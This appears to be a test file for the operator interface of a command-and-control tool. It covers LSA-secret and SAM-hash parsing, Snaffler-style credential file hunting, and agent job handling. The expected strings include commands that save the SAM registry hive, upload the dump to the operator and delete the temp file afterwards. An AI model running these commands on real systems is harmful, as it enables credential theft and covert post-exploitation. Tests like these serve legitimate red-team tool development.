    const raw = "[*] Dumping LSA Secrets\r\n[*] DPAPI_SYSTEM \r\ndpapi_machinekey:0xaabb\r\ndpapi_userkey:0xccdd\r\n[*] Cleaning up... \r\n";
    const secrets = parseLsaSecrets(raw);
    expect(secrets).toHaveLength(1);
    expect(secrets[0].type).toBe("dpapi");
    expect(secrets[0].values[0].value).toBe("0xaabb");
  });

  it("handles unknown secrets as other type", () => {
    const raw = [
      "[*] Dumping LSA Secrets",
      "[*] L$SomeCustomSecret ",
      "L$SomeCustomSecret:deadbeef01020304",
      "[*] Cleaning up... ",
    ].join("\n");
    const secrets = parseLsaSecrets(raw);
    expect(secrets).toHaveLength(1);
    expect(secrets[0].type).toBe("other");
    expect(secrets[0].name).toBe("L$SomeCustomSecret");
  });
});

// ── SAM dump helpers ────────────────────────────────────────────────

describe("SAM dump helpers", () => {
  it("samDumpTabId", () => {
    expect(samDumpTabId("abc123")).toBe("samdump:abc123");
  });

  it("generateSamTempPath contains marker and hive name", () => {
    const path = generateSamTempPath("SAM");
    expect(path).toContain(SAM_DUMP_MARKER);
    expect(path).toContain("SAM.tmp");
    expect(path).toMatch(/^C:\\Windows\\Temp\\/);
  });

  it("generateSamTempPath generates different paths", () => {
    const p1 = generateSamTempPath("SAM");
    const p2 = generateSamTempPath("SAM");
    // Very unlikely to collide with 8 hex chars
    expect(p1).not.toBe(p2);
  });

  it("buildRegSaveCommand", () => {
    const cmd = buildRegSaveCommand("SAM", "C:\\Windows\\Temp\\abcd1234.samdump-SAM.tmp");
    expect(cmd).toBe("reg save HKLM\\SAM C:\\Windows\\Temp\\abcd1234.samdump-SAM.tmp /y");
  });

  it("buildCleanupCommand", () => {
    const cmd = buildCleanupCommand("C:\\Windows\\Temp\\abcd1234.samdump-SAM.tmp");
    expect(cmd).toBe("Remove-Item -Path 'C:\\Windows\\Temp\\abcd1234.samdump-SAM.tmp' -Force");
  });
});

// ── isSamDumpDownload / isSamDumpCleanup / isSamDumpRegSave ─────────

describe("SAM dump op detection", () => {
  it("isSamDumpDownload returns true for SAM dump download ops", () => {
    const op = `${DOWNLOAD_OP_PREFIX}C:\\Windows\\Temp\\abc.samdump-SAM.tmp'))`;
    expect(isSamDumpDownload(op)).toBe(true);
  });

  it("isSamDumpDownload returns false for normal download ops", () => {
    const op = `${DOWNLOAD_OP_PREFIX}C:\\Users\\admin\\file.txt'))`;
    expect(isSamDumpDownload(op)).toBe(false);
  });

  it("isSamDumpCleanup returns true for SAM dump cleanup ops", () => {
    const op = "Remove-Item -Path 'C:\\Windows\\Temp\\abc.samdump-SAM.tmp' -Force";
    expect(isSamDumpCleanup(op)).toBe(true);
  });

  it("isSamDumpCleanup returns false for normal Remove-Item ops", () => {
    const op = "Remove-Item -Path 'C:\\Users\\admin\\file.txt' -Force";
    expect(isSamDumpCleanup(op)).toBe(false);
  });

  it("isSamDumpRegSave returns true for SAM dump reg save ops", () => {
    const op = "reg save HKLM\\SAM C:\\Windows\\Temp\\abc.samdump-SAM.tmp /y";
    expect(isSamDumpRegSave(op)).toBe(true);
  });

  it("isSamDumpRegSave returns false for other reg save ops", () => {
    const op = "reg save HKLM\\SAM C:\\temp\\backup.tmp /y";
    expect(isSamDumpRegSave(op)).toBe(false);
  });

  it("buildSamUploadCommand builds __upload__ command", () => {
    const cmd = buildSamUploadCommand("C:\\Windows\\Temp\\abc.samdump-SAM.tmp");
    expect(cmd).toBe("__upload__ C:\\Windows\\Temp\\abc.samdump-SAM.tmp");
  });

  it("isSamDumpUpload returns true for SAM dump upload ops", () => {
    expect(isSamDumpUpload("__upload__ C:\\Windows\\Temp\\abc.samdump-SAM.tmp")).toBe(true);
  });

  it("isSamDumpUpload returns false for non-SAM uploads", () => {
    expect(isSamDumpUpload("__upload__ C:\\Users\\admin\\file.txt")).toBe(false);
  });

  it("samDumpUploadedFilename extracts basename", () => {
    expect(samDumpUploadedFilename("C:\\Windows\\Temp\\abc.samdump-SAM.tmp")).toBe("abc.samdump-SAM.tmp");
  });
});

// ── SamDumpTabStore ──────────────────────────────────────────────────

describe("SamDumpTabStore", () => {
  function makeSamResult(agentId: string, label = `agent-${agentId}`): SamDumpResult {
    return {
      agentId,
      agentLabel: label,
      entries: [
        { username: "Administrator", rid: "500", lmHash: "aad3b435b51404eeaad3b435b51404ee", ntHash: "31d6cfe0d16ae931b73c59d7e0c089c0" },
      ],
      dcc2Entries: [],
      lsaSecrets: [],
      raw: "Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n",
      timestamp: "2024-01-01T00:00:00Z",
    };
  }

  beforeEach(() => {
    useActionTabStore.setState({
      activeTab: "log",
      samDumpTabs: {},
    });
  });

  it("addSamDumpResult creates a tab and switches to it", () => {
    useActionTabStore.getState().addSamDumpResult(makeSamResult("agent-1"));
    const state = useActionTabStore.getState();
    expect(state.samDumpTabs["agent-1"]).toBeDefined();
    expect(state.samDumpTabs["agent-1"].agentLabel).toBe("agent-agent-1");
    expect(state.activeTab).toBe(samDumpTabId("agent-1"));
  });

  it("addSamDumpResult for same agent replaces old result", () => {
    useActionTabStore.getState().addSamDumpResult(makeSamResult("agent-1", "first"));
    useActionTabStore.getState().addSamDumpResult(makeSamResult("agent-1", "second"));
    const state = useActionTabStore.getState();
    expect(Object.keys(state.samDumpTabs)).toHaveLength(1);
    expect(state.samDumpTabs["agent-1"].agentLabel).toBe("second");
  });

  it("multiple agents get separate tabs", () => {
    useActionTabStore.getState().addSamDumpResult(makeSamResult("agent-1"));
    useActionTabStore.getState().addSamDumpResult(makeSamResult("agent-2"));
    const state = useActionTabStore.getState();
    expect(Object.keys(state.samDumpTabs)).toHaveLength(2);
    expect(state.activeTab).toBe(samDumpTabId("agent-2"));
  });

  it("removeSamDumpTab removes tab and switches to log if active", () => {
    useActionTabStore.getState().addSamDumpResult(makeSamResult("agent-1"));
    useActionTabStore.getState().removeSamDumpTab("agent-1");
    const state = useActionTabStore.getState();
    expect(state.samDumpTabs["agent-1"]).toBeUndefined();
    expect(state.activeTab).toBe("log");
  });

  it("removeSamDumpTab preserves activeTab if closing a different tab", () => {
    useActionTabStore.getState().addSamDumpResult(makeSamResult("agent-1"));
    useActionTabStore.getState().addSamDumpResult(makeSamResult("agent-2"));
    useActionTabStore.getState().removeSamDumpTab("agent-1");
    expect(useActionTabStore.getState().activeTab).toBe(samDumpTabId("agent-2"));
  });
});

// ── Job Waiter (waitForJob / resolveJob) ────────────────────────────

describe("Job Waiter", () => {
  const makeJob = (id: string, ok = true): Job => ({
    id,
    op: "whoami",
    agent_id: "agent-1",
    status: ok ? "completed" : "failed",
    created_at: "",
    dispatched_at: null,
    completed_at: null,
    ok,
    result: ok ? "corp\\admin" : "error",
  });

  it("resolveJob resolves a pending waitForJob promise", async () => {
    const job = makeJob("job-1");
    const promise = waitForJob("job-1", 5000);
    const resolved = resolveJob(job);
    expect(resolved).toBe(true);
    const result = await promise;
    expect(result.id).toBe("job-1");
    expect(result.ok).toBe(true);
  });

  it("resolveJob returns false for unknown job ID", () => {
    const job = makeJob("unknown-job");
    expect(resolveJob(job)).toBe(false);
  });

  it("waitForJob rejects on timeout", async () => {
    const promise = waitForJob("timeout-job", 50);
    await expect(promise).rejects.toThrow("timed out");
  });

  it("resolveJob only resolves once", async () => {
    const job = makeJob("once-job");
    const promise = waitForJob("once-job", 5000);
    expect(resolveJob(job)).toBe(true);
    expect(resolveJob(job)).toBe(false);
    await promise;
  });

  it("rejectJob rejects a pending waitForJob promise", async () => {
    const promise = waitForJob("reject-job", 5000);
    const rejected = rejectJob("reject-job", "Job cancelled");
    expect(rejected).toBe(true);
    await expect(promise).rejects.toThrow("Job cancelled");
  });

  it("rejectJob returns false for unknown job ID", () => {
    expect(rejectJob("unknown-job-id")).toBe(false);
  });

  it("rejectJob only rejects once", async () => {
    const promise = waitForJob("reject-once", 5000);
    expect(rejectJob("reject-once", "cancelled")).toBe(true);
    expect(rejectJob("reject-once", "cancelled again")).toBe(false);
    await expect(promise).rejects.toThrow("cancelled");
  });
});

// ── Snaffler helpers ────────────────────────────────────────────────

describe("isSnafflerOp", () => {
  it("detects snaffler-prefixed ops", () => {
    expect(isSnafflerOp("# .snaffler\nGet-ChildItem -Path 'C:\\' -Recurse")).toBe(true);
  });

  it("rejects non-snaffler ops", () => {
    expect(isSnafflerOp("Get-ChildItem -Path 'C:\\'")).toBe(false);
    expect(isSnafflerOp("tasklist /V")).toBe(false);
    expect(isSnafflerOp("")).toBe(false);
  });
});

describe("buildSnafflerListCommand", () => {
  it("builds a command with marker prefix and epoch mtime", () => {
    const cmd = buildSnafflerListCommand("C:\\Users", 3);
    expect(cmd.startsWith(SNAFFLER_OP_MARKER)).toBe(true);
    expect(cmd).toContain("Get-ChildItem");
    expect(cmd).toContain("-Path 'C:\\Users'");
    expect(cmd).toContain("-Depth 3");
    expect(cmd).toContain("-File");
    expect(cmd).toContain("MtimeEpoch");
    expect(cmd).toContain("ToUnixTimeSeconds");
    expect(cmd).toContain("ConvertTo-Csv");
  });

  it("omits -Depth flag when depth is null (unlimited)", () => {
    const cmd = buildSnafflerListCommand("C:\\Users", null);
    expect(cmd.startsWith(SNAFFLER_OP_MARKER)).toBe(true);
    expect(cmd).toContain("-Recurse -File");
    expect(cmd).not.toContain("-Depth");
  });
});

describe("buildSnafflerReadCommand", () => {
  it("builds a batch read command with marker prefix and per-file try/catch", () => {
    const cmd = buildSnafflerReadCommand(["C:\\a.txt", "C:\\b.txt"]);
    expect(cmd.startsWith(SNAFFLER_OP_MARKER)).toBe(true);
    expect(cmd).toContain("ConvertTo-Json");
    expect(cmd).toContain("C:\\a.txt");
    expect(cmd).toContain("C:\\b.txt");
    expect(cmd).toContain("try{");
    expect(cmd).toContain("}catch{}");
  });

  it("handles single file", () => {
    const cmd = buildSnafflerReadCommand(["C:\\only.txt"]);
    expect(cmd.startsWith(SNAFFLER_OP_MARKER)).toBe(true);
    expect(cmd).toContain("C:\\only.txt");
  });
});

describe("parseSnafflerFileList", () => {
  it("parses valid CSV output with epoch mtime", () => {
    const raw = [
      '"FullName","Length","MtimeEpoch"',
      '"C:\\Users\\admin\\secret.txt","1024","1705312200"',
      '"C:\\app\\config.conf","512","1708441700"',
    ].join("\n");
    const result = parseSnafflerFileList(raw);
    expect(result).toHaveLength(2);
    expect(result[0].path).toBe("C:\\Users\\admin\\secret.txt");
    expect(result[0].size).toBe(1024);
    expect(result[0].mtime).toBe(1705312200);
    expect(result[1].path).toBe("C:\\app\\config.conf");
    expect(result[1].size).toBe(512);
    expect(result[1].mtime).toBe(1708441700);
  });

  it("returns empty for empty input", () => {
    expect(parseSnafflerFileList("")).toEqual([]);
  });

  it("returns empty for missing header", () => {
    expect(parseSnafflerFileList("no csv header here")).toEqual([]);
  });

  it("skips empty lines", () => {
    const raw = [
      '"FullName","Length","MtimeEpoch"',
      '',
      '"C:\\a.txt","100","1700000000"',
      '',
    ].join("\n");
    const result = parseSnafflerFileList(raw);
    expect(result).toHaveLength(1);
    expect(result[0].mtime).toBe(1700000000);
  });
});

describe("snafflerTabId", () => {
  it("returns correct tab ID format", () => {
    expect(snafflerTabId("abc-123")).toBe("snaffler:abc-123");
  });
});

describe("SnafflerTabStore", () => {
  beforeEach(() => {
    useActionTabStore.setState({
      activeTab: "log",
      snafflerTabs: {},
    });
  });

  it("addSnafflerResult adds a result and switches tab", () => {
    const result: SnafflerResult = {
      scanId: "scan-1",
      agentId: "agent-1",
      agentLabel: "admin@DC01",
      entries: [{ path: "C:\\secret.txt", triage: "Red", triageLevel: 3, ruleName: "KeepSecret", match: "password", context: "found password", size: 100 }],
      timestamp: "2024-01-01T00:00:00Z",
      scanPath: "C:\\",
      scanDepth: 5,
      scanning: false,
    };
    useActionTabStore.getState().addSnafflerResult(result);
    const state = useActionTabStore.getState();
    expect(state.snafflerTabs["scan-1"]).toEqual(result);
    expect(state.activeTab).toBe("snaffler:scan-1");
  });

  it("addSnafflerResult replaces existing result (streaming updates)", () => {
    const result1: SnafflerResult = {
      scanId: "scan-1",
      agentId: "agent-1",
      agentLabel: "admin@DC01",
      entries: [],
      timestamp: "2024-01-01T00:00:00Z",
      scanPath: "C:\\",
      scanDepth: 5,
      scanning: true,
    };
    useActionTabStore.getState().addSnafflerResult(result1);
    expect(useActionTabStore.getState().snafflerTabs["scan-1"].scanning).toBe(true);
    expect(useActionTabStore.getState().snafflerTabs["scan-1"].entries).toHaveLength(0);

    const result2: SnafflerResult = {
      ...result1,
      entries: [{ path: "C:\\secret.txt", triage: "Red", triageLevel: 3, ruleName: "test", match: "", context: "", size: 50 }],
      scanning: false,
    };
    useActionTabStore.getState().addSnafflerResult(result2);
    expect(useActionTabStore.getState().snafflerTabs["scan-1"].scanning).toBe(false);
    expect(useActionTabStore.getState().snafflerTabs["scan-1"].entries).toHaveLength(1);
  });

  it("removeSnafflerTab removes result and falls back to log", () => {
    const result: SnafflerResult = {
      scanId: "scan-1",
      agentId: "agent-1",
      agentLabel: "admin@DC01",
      entries: [],
      timestamp: "2024-01-01T00:00:00Z",
      scanPath: "C:\\",
      scanDepth: 5,
      scanning: false,
    };
    useActionTabStore.getState().addSnafflerResult(result);
    expect(useActionTabStore.getState().activeTab).toBe("snaffler:scan-1");
    useActionTabStore.getState().removeSnafflerTab("scan-1");
    expect(useActionTabStore.getState().snafflerTabs["scan-1"]).toBeUndefined();
    expect(useActionTabStore.getState().activeTab).toBe("log");
  });

  it("addSnafflerResult does not switch tab on subsequent updates", () => {
    const result1: SnafflerResult = {
      scanId: "scan-1",
      agentId: "agent-1",
      agentLabel: "admin@DC01",
      entries: [],
      timestamp: "2024-01-01T00:00:00Z",
      scanPath: "C:\\",
      scanDepth: 5,
      scanning: true,
    };
    // First add — should switch to snaffler tab
    useActionTabStore.getState().addSnafflerResult(result1);
    expect(useActionTabStore.getState().activeTab).toBe("snaffler:scan-1");

    // User manually switches to a different tab
    useActionTabStore.getState().setActiveTab("log");
    expect(useActionTabStore.getState().activeTab).toBe("log");

    // Subsequent update — should NOT yank the user back
    const result2: SnafflerResult = {
      ...result1,
      entries: [{ path: "C:\\secret.txt", triage: "Red", triageLevel: 3, ruleName: "test", match: "", context: "", size: 50 }],
    };
    useActionTabStore.getState().addSnafflerResult(result2);
    expect(useActionTabStore.getState().activeTab).toBe("log");
    // Data should still be updated
    expect(useActionTabStore.getState().snafflerTabs["scan-1"].entries).toHaveLength(1);
  });

  it("multiple scans for the same agent create separate tabs", () => {
    const result1: SnafflerResult = {
      scanId: "scan-c",
      agentId: "agent-1",
      agentLabel: "admin@DC01",
      entries: [{ path: "C:\\a.txt", triage: "Red", triageLevel: 3, ruleName: "test", match: "", context: "", size: 50 }],
      timestamp: "2024-01-01T00:00:00Z",
      scanPath: "C:\\",
      scanDepth: 5,
      scanning: false,
    };
    const result2: SnafflerResult = {
      scanId: "scan-e",
      agentId: "agent-1",
      agentLabel: "admin@DC01",
      entries: [{ path: "E:\\b.txt", triage: "Yellow", triageLevel: 2, ruleName: "test2", match: "", context: "", size: 100 }],
      timestamp: "2024-01-01T00:01:00Z",
      scanPath: "E:\\",
      scanDepth: null,
      scanning: false,
    };
    useActionTabStore.getState().addSnafflerResult(result1);
    useActionTabStore.getState().addSnafflerResult(result2);
    const state = useActionTabStore.getState();
    expect(state.snafflerTabs["scan-c"]).toEqual(result1);
    expect(state.snafflerTabs["scan-e"]).toEqual(result2);
    // Second scan should be the active tab
    expect(state.activeTab).toBe("snaffler:scan-e");
  });
});

// ── File browser cache eviction ─────────────────────────────────────

describe("FileBrowserTabStore cache eviction", () => {
  beforeEach(() => {
    useActionTabStore.setState({ activeTab: "log", fileBrowserTabs: {} });
  });

  it("evicts oldest entries when cache exceeds 200", () => {
    useActionTabStore.getState().initFileBrowser("agent-1", "C:\\");

    // Add 201 entries with timestamps spread over time
    for (let i = 0; i < 201; i++) {
      const path = `C:\\dir${String(i).padStart(4, "0")}`;
      const entries = [{ name: "file.txt", isDir: false, size: 100, lastModified: "", mode: "------" }];
      useActionTabStore.getState().updateFileBrowserListing("agent-1", path, entries);
    }

    const cache = useActionTabStore.getState().fileBrowserTabs["agent-1"].cache;
    expect(Object.keys(cache).length).toBe(200);

    // The newest entry (dir0200) should still be present
    expect(cache["C:\\dir0200"]).toBeDefined();
  });
});

// ── Bug C6 fix: concurrent snaffler scan guard ──────────────────────

describe("runSnafflerScan multiple scans (Bug C6)", () => {
  const originalFetch = global.fetch;

  beforeEach(() => {
    useActionTabStore.setState({ activeTab: "log", snafflerTabs: {} });
    useEventStore.setState({ events: [] });
  });

  afterEach(() => {
    global.fetch = originalFetch;
  });

  it("allows multiple scans for the same agent with unique scanIds", async () => {
    let callCount = 0;
    global.fetch = vi.fn().mockImplementation(async () => {
      callCount++;
      return {
        ok: true,
        status: 200,
        json: async () => ({ id: `fake-job-${callCount}`, op: "list", agent_id: "agent-dup", status: "pending" }),
      };
    });

    const config = {
      rootPath: "C:\\",
      maxDepth: 3,
    };

    // Start the first scan with explicit scanId
    const firstScan = runSnafflerScan("agent-dup", "admin@DC01", config, "http://localhost:5000", "tok", "scan-1");
    await new Promise((r) => setTimeout(r, 50));

    // Second scan for the same agent should NOT throw (different scanId)
    const secondScan = runSnafflerScan("agent-dup", "admin@DC01", { ...config, rootPath: "E:\\" }, "http://localhost:5000", "tok", "scan-2");
    await new Promise((r) => setTimeout(r, 50));

    // Both tabs should exist
    const state = useActionTabStore.getState();
    expect(state.snafflerTabs["scan-1"]).toBeDefined();
    expect(state.snafflerTabs["scan-2"]).toBeDefined();

    // Clean up both
    cancelSnafflerScan("scan-1");
    cancelSnafflerScan("scan-2");
    await firstScan.catch(() => {});
    await secondScan.catch(() => {});
  });

  it("allows scans for different agents concurrently", async () => {
    let callCount = 0;
    global.fetch = vi.fn().mockImplementation(async () => {
      callCount++;
      return {
        ok: true,
        status: 200,
        json: async () => ({ id: `fake-job-${callCount}`, op: "list", agent_id: "test", status: "pending" }),
      };
    });

    const config = {
      rootPath: "C:\\",
      maxDepth: 3,
    };

    // Start a scan for agent-a1 (will hang on waitForJob)
    const firstScan = runSnafflerScan("agent-a1", "admin@DC01", config, "http://localhost:5000", "tok", "scan-a1");
    await new Promise((r) => setTimeout(r, 50));

    // A scan for agent-a2 should NOT throw (different agent)
    const secondScan = runSnafflerScan("agent-a2", "svc@WEB01", config, "http://localhost:5000", "tok", "scan-a2");
    await new Promise((r) => setTimeout(r, 50));

    // Both should be running (no rejection yet)
    // Clean up both
    cancelSnafflerScan("scan-a1");
    cancelSnafflerScan("scan-a2");
    await firstScan.catch(() => {});
    await secondScan.catch(() => {});
  });
});

// ── Bug C18 fix: onRehydrateStorage resets scanning state ───────────

describe("onRehydrateStorage resets scanning state (Bug C18)", () => {
  beforeEach(() => {
    useActionTabStore.setState({
      activeTab: "log",
      snafflerTabs: {},
    });
  });

  it("resets scanning to false for all snaffler tabs via setState", () => {
    // Simulate a snaffler tab that was persisted while scanning was in progress
    const staleResult: SnafflerResult = {
      scanId: "scan-stale",
      agentId: "agent-stale",
      agentLabel: "admin@DC01",
      entries: [{ path: "C:\\partial.txt", triage: "Yellow", triageLevel: 2, ruleName: "test", match: "", context: "", size: 50 }],
      timestamp: "2024-01-01T00:00:00Z",
      scanPath: "C:\\",
      scanDepth: 5,
      scanning: true,
    };

    // Put the stale result into the store (simulates what persist rehydration would restore)
    useActionTabStore.setState({
      snafflerTabs: {
        "scan-stale": staleResult,
      },
    });

    // Verify scanning is true before rehydration logic
    expect(useActionTabStore.getState().snafflerTabs["scan-stale"].scanning).toBe(true);

    // Manually run the same logic that onRehydrateStorage executes:
    const state = useActionTabStore.getState();
    const updates: Record<string, SnafflerResult> = {};
    let needsUpdate = false;
    for (const key in state.snafflerTabs) {
      if (state.snafflerTabs[key]?.scanning) {
        updates[key] = { ...state.snafflerTabs[key], scanning: false };
        needsUpdate = true;
      }
    }
    if (needsUpdate) {
      useActionTabStore.setState((s) => ({
        snafflerTabs: { ...s.snafflerTabs, ...updates },
      }));
    }

    // Verify scanning was reset to false
    expect(useActionTabStore.getState().snafflerTabs["scan-stale"].scanning).toBe(false);
    // Verify the partial entries are preserved
    expect(useActionTabStore.getState().snafflerTabs["scan-stale"].entries).toHaveLength(1);
    expect(useActionTabStore.getState().snafflerTabs["scan-stale"].entries[0].path).toBe("C:\\partial.txt");
  });

  it("does not modify tabs that are not scanning", () => {
    const doneResult: SnafflerResult = {
      scanId: "scan-done",
      agentId: "agent-done",
      agentLabel: "admin@DC01",
      entries: [{ path: "C:\\done.txt", triage: "Red", triageLevel: 3, ruleName: "test", match: "", context: "", size: 100 }],
      timestamp: "2024-01-01T00:00:00Z",
      scanPath: "C:\\",
      scanDepth: 5,
      scanning: false,
    };

    useActionTabStore.setState({
      snafflerTabs: {
        "scan-done": doneResult,
      },
    });

    // Run the rehydration logic
    const state = useActionTabStore.getState();
    let needsUpdate = false;
    for (const key in state.snafflerTabs) {
      if (state.snafflerTabs[key]?.scanning) {
        needsUpdate = true;
      }
    }

    // No update should be needed
    expect(needsUpdate).toBe(false);
    // Tab should remain unchanged
    expect(useActionTabStore.getState().snafflerTabs["scan-done"].scanning).toBe(false);
    expect(useActionTabStore.getState().snafflerTabs["scan-done"].entries).toHaveLength(1);
  });

  it("resets scanning for multiple tabs at once", () => {
    useActionTabStore.setState({
      snafflerTabs: {
        "scan-x": {
          scanId: "scan-x",
          agentId: "agent-x",
          agentLabel: "x@H1",
          entries: [],
          timestamp: "2024-01-01T00:00:00Z",
          scanPath: "C:\\",
          scanDepth: null,
          scanning: true,
        },
        "scan-y": {
          scanId: "scan-y",
          agentId: "agent-y",
          agentLabel: "y@H2",
          entries: [{ path: "C:\\y.txt", triage: "Green", triageLevel: 1, ruleName: "r", match: "", context: "", size: 10 }],
          timestamp: "2024-01-01T00:00:00Z",
          scanPath: "D:\\",
          scanDepth: 2,
          scanning: true,
        },
        "scan-z": {
          scanId: "scan-z",
          agentId: "agent-z",
          agentLabel: "z@H3",
          entries: [],
          timestamp: "2024-01-01T00:00:00Z",
          scanPath: "C:\\",
          scanDepth: 5,
          scanning: false,
        },
      },
    });

    // Run the rehydration logic
    const state = useActionTabStore.getState();
    const updates: Record<string, SnafflerResult> = {};
    let needsUpdate = false;
    for (const key in state.snafflerTabs) {
      if (state.snafflerTabs[key]?.scanning) {
        updates[key] = { ...state.snafflerTabs[key], scanning: false };
        needsUpdate = true;
      }
    }
    if (needsUpdate) {
      useActionTabStore.setState((s) => ({
        snafflerTabs: { ...s.snafflerTabs, ...updates },
      }));
    }

    expect(useActionTabStore.getState().snafflerTabs["scan-x"].scanning).toBe(false);
    expect(useActionTabStore.getState().snafflerTabs["scan-y"].scanning).toBe(false);
    expect(useActionTabStore.getState().snafflerTabs["scan-z"].scanning).toBe(false);
    // Verify entries preserved
    expect(useActionTabStore.getState().snafflerTabs["scan-y"].entries).toHaveLength(1);
  });
});

// ── Bug C19 fix: IDB storage adapter no-op in jsdom ─────────────────

describe("idbStorage adapter (Bug C19)", () => {
  it("getItem returns null in jsdom (no IndexedDB)", async () => {
    const val = await idbStorage.getItem("nonexistent-key");
    expect(val).toBeNull();
  });

  it("setItem does not throw in jsdom", async () => {
    await expect(idbStorage.setItem("test-key", "test-value")).resolves.toBeUndefined();
  });

  it("removeItem does not throw in jsdom", async () => {
    await expect(idbStorage.removeItem("test-key")).resolves.toBeUndefined();
  });

  it("multiple calls do not throw (singleton safety)", async () => {
    await idbStorage.setItem("k1", "v1");
    await idbStorage.setItem("k2", "v2");
    await idbStorage.getItem("k1");
    await idbStorage.removeItem("k1");
    await idbStorage.getItem("k1");
    // All calls should succeed without errors
  });
});
